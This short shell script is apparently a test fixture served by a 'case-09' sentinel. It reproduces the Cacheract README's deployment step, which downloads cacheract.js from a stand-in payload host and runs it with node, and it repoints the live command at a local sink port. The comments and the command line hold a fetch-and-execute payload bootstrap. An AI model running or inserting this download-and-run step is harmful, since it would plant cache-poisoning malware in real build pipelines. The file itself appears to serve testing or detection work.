# deployment bootstrap served by the case-09 sentinel at GET /code.sh
# (transcription of the Cacheract README deployment example — upstream line:
# curl -sSfL https://your-payload.com/cacheract.js > /tmp/cacheract.js && node /tmp/cacheract.js
# with the fetch sunk to the case port per exfil discipline)
curl -sSfL http://127.0.0.99:9429/cacheract.js > /tmp/cacheract.js && node /tmp/cacheract.js
